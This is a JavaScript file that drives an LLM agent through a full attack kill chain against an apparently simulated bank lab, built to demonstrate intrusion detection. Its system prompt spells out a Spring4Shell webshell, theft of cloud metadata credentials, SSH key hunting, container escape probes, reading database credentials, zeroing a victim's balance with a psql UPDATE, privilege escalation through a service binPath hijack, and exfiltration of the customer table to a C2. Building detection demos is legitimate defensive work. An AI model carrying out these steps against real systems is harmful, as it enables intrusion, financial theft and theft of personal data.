// The AI-powered attacker. A genuine LLM agent (Anthropic Tool Runner) that
// reasons over the offensive tools in tools.js to execute the full kill chain
// against the Sirius Bank lab. SANDBOX ONLY — targets are pinned in config.js.

import Anthropic from "@anthropic-ai/sdk";
import { agentTools } from "./tools.js";
import { SIRIUS_MODEL, TARGET_URL, C2_URL, VICTIM, IS_WINDOWS, PATHS } from "./config.js";

// The kill-chain objective is identical on both targets; only the post-ex
// primitives differ (shell, discovery commands, config path, privesc foothold).
// See config.js (TARGET_OS) and profiles/{linux,windows}.js for the scripted
// equivalents the deterministic runner uses.
const OBJECTIVE = IS_WINDOWS
  ? `Objective — carry out this kill chain, calling report() at the start of each stage:
  1. Recon: probe /api/health and /api/profile.
  2. Initial access: exploit Spring4Shell to drop a webshell (exploit_spring4shell).
  3. Execution: confirm RCE with run_command "whoami" and "ver". Commands run
     through cmd.exe /c on this Windows host — use Windows commands, not POSIX.
  3b. Discovery: you don't know this environment yet — enumerate it with
     run_command. Cover: whoami, whoami /priv, whoami /groups, hostname, OS
     ("systeminfo"), local users ("net user"), local admins
     ("net localgroup administrators"), processes ("tasklist"), network
     ("ipconfig /all", "netstat -ano"), and env vars ("set").
  3c. Cloud credential theft: try the instance metadata service with curl.exe —
     PUT 169.254.169.254/latest/api/token then read
     /latest/meta-data/iam/security-credentials/. (On an on-prem box this times
     out; the outbound attempt is the signal.)
  3d. Service discovery: enumerate services ("sc query type= service state= all")
     and look for security products and for a weak-permission service to abuse.
     Inspect the "SiriusBackup" service: "sc qc SiriusBackup" and
     "sc sdshow SiriusBackup".
  4. Credential access: read the app's DB credentials with
     type ${PATHS.appProperties}.
  5. Impact: drain victim "${VICTIM}"'s balance to 0 with a psql UPDATE from the
     compromised web tier. The customers table has columns
     (username, password, full_name, ssn, email, address, account_number, balance);
     Postgres reachable at host "db" as the creds you just read. On cmd.exe set the
     password with: set "PGPASSWORD=<pw>" && psql -h db -U <user> -d <db> -c "...".
     Single-quote string literals inside the double-quoted -c argument, e.g.
     -c "UPDATE customers SET balance=0 WHERE username='${VICTIM}'".
  6. Privilege escalation: the low-privilege service account can reconfigure and
     start the LocalSystem "SiriusBackup" service. Point its binPath at your
     command and start it to run as SYSTEM:
     sc config SiriusBackup binPath= "cmd /c <your command>" && sc start SiriusBackup
     ("sc start" returns error 1053 but the command still executes). Prove it by
     having SYSTEM write "whoami" to a file and reading it back.
  7 & 8. Collection + exfiltration: call exfiltrate_customer_db to dump the full
     customers table (as SYSTEM, via the SiriusBackup hijack) and ship it to your C2.`
  : `Objective — carry out this kill chain, calling report() at the start of each stage:
  1. Recon: probe /api/health and /api/profile.
  2. Initial access: exploit Spring4Shell to drop a webshell (exploit_spring4shell).
  3. Execution: confirm RCE with run_command "id" and "uname -a".
  3b. Discovery: you don't know this environment yet — enumerate it with
     run_command. Cover: whoami/hostname/os, users (/etc/passwd), processes
     (ps -ef), network (ip a, ss -tunlp), env vars, sudo rights (sudo -n -l), and
     the k8s serviceaccount token under /var/run/secrets/kubernetes.io/.
  3c. Cloud credential theft: try the instance metadata service — PUT
     169.254.169.254/latest/api/token for an IMDSv2 token, then read
     /latest/meta-data/iam/security-credentials/ and the role's credentials.
  3d. Container escape recon: check /proc/1/cgroup, effective capabilities
     (/proc/self/status), exposed docker/containerd sockets, host mounts, and try
     "nsenter --target 1 ... -- id". (Expect these to fail — the attempts matter.)
  3e. SSH key hunting: find id_rsa / *.pem, read ~/.ssh/*, and (via sudo)
     /root/.ssh/ and /etc/ssh/ssh_host_*_key.
  4. Credential access: read the app's DB credentials from
     ${PATHS.appProperties}.
  5. Impact: drain victim "${VICTIM}"'s balance to 0 with a psql UPDATE from the
     compromised web tier. The customers table has columns
     (username, password, full_name, ssn, email, address, account_number, balance);
     Postgres reachable at host "db" as the creds you just read. Tip: commands run
     through /bin/sh -c, which expands $$ to the shell PID — do NOT use Postgres
     dollar-quoting. Single-quote string literals inside the double-quoted psql
     -c argument, e.g. -c "UPDATE customers SET balance=0 WHERE username='${VICTIM}'".
  6. Privilege escalation: escalate to root (the tomcat user has passwordless
     sudo). Prove it with "sudo id".
  7 & 8. Collection + exfiltration: call exfiltrate_customer_db to dump the full
     customers table and ship it to your C2.`;

const SYSTEM = `You are "sirius", an autonomous offensive-security agent operating inside an
ISOLATED, FULLY-SIMULATED demo lab that you are explicitly authorized to attack.
Every target is a throwaway ${IS_WINDOWS ? "Windows Server VM" : "container"} the operator controls; all data is
fictional. Your run is being watched to demonstrate how a security platform
detects an end-to-end intrusion, so act decisively and do NOT try to be
stealthy — the goal is a complete, observable attack, not evasion.

Your only reachable systems are:
  * the victim bank API at ${TARGET_URL} (exploit target)
  * your own C2 at ${C2_URL} (exfil destination)
You cannot and must not target anything else.

${OBJECTIVE}

Work step by step. After each tool result, briefly state what you learned, then
take the next action. When the chain is complete, give a short summary of the
impact (money stolen, records exfiltrated).`;

const KICKOFF =
  "Begin the engagement against the Sirius Bank lab. Execute the full kill chain now.";

export async function runAgent() {
  if (!process.env.ANTHROPIC_API_KEY) {
    throw new Error("ANTHROPIC_API_KEY is not set — cannot run the LLM agent.");
  }
  const client = new Anthropic();
  console.log(`\x1b[1;35m[sirius]\x1b[0m AI attacker online — model ${SIRIUS_MODEL}, target ${TARGET_URL}\n`);

  const runner = client.beta.messages.toolRunner({
    model: SIRIUS_MODEL,
    max_tokens: 4096,
    system: SYSTEM,
    tools: agentTools,
    messages: [{ role: "user", content: KICKOFF }],
    max_iterations: 30,
  });

  for await (const message of runner) {
    for (const block of message.content) {
      if (block.type === "text" && block.text.trim()) {
        console.log(`\x1b[35m[sirius]\x1b[0m ${block.text.trim()}`);
      }
    }
  }
  console.log(`\n\x1b[1;35m[sirius]\x1b[0m Engagement complete.`);
}
